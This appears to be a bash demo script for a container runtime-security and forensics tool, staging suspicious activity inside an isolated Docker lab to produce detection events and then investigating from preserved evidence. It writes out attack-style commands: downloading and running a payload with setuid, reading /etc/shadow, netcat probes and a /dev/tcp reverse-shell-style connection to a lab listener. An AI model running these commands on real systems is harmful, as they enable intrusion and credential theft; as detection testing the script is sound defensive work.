#!/usr/bin/env bash
# End-to-end demo. Prereqs: backend running, agent running, Falco running (see README).
set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
cd "$HERE/lab"
API="${API_URL:-http://127.0.0.1:8000}"
V=lab-victim
say() { printf '\n\033[1;36m== %s\033[0m\n' "$*"; }

say "Building and starting the isolated lab"
docker compose up -d --build || { echo "lab failed to start"; exit 1; }
sleep 4
CID=$(docker inspect -f '{{.Id}}' $V)
echo "Victim container id: $CID"

say "1. Suspicious shell + recon";            docker exec $V sh -c 'id; whoami; uname -a'; sleep 2
say "2. Download harmless test script";       docker exec $V curl -s http://lab-webserver:8080/payload.sh -o /tmp/payload.sh; sleep 2
say "3. Modify permissions + execute it";     docker exec $V sh -c 'chmod u+s /tmp/payload.sh; chmod +x /tmp/payload.sh; /tmp/payload.sh'; sleep 2
say "4. Unauthorized access attempt";         docker exec $V su nobody -s /bin/sh -c 'cat /etc/shadow' 2>&1 | head -2; sleep 1
say "5. Read synthetic secret";               docker exec $V cat /srv/secrets/db_password.txt >/dev/null; sleep 1
say "6. Unusual outbound connections";        docker exec $V sh -c 'nc -zv -w2 lab-listener 4444; curl -s -m2 http://lab-webserver:9999/ || true'; sleep 1
say "7. Reverse-shell-style (benign) demo";   docker exec $V bash -c 'exec 3<>/dev/tcp/lab-listener/4444; echo "LAB-DEMO hello" >&3; head -n1 <&3'; sleep 6

say "8. Stop and DELETE the victim container"
docker stop $V >/dev/null; docker rm -f $V >/dev/null
sleep 3
if docker inspect "$CID" >/dev/null 2>&1; then echo "ERROR: container still exists"; else echo "Confirmed: container $CID no longer exists in Docker."; fi

say "Investigation from preserved evidence only"
CASE=$(curl -s "$API/api/lookup?q=${CID:0:12}" | python3 -c 'import sys,json; print(json.load(sys.stdin)["case_id"])')
echo "Case: $CASE"
python3 "$HERE/summarize.py" "$API" "$CASE"
echo
echo "Open the dashboard and enter container id ${CID:0:12} (or $CASE). PDF: $API/api/cases/$CASE/report.pdf"
docker compose down >/dev/null 2>&1 || true
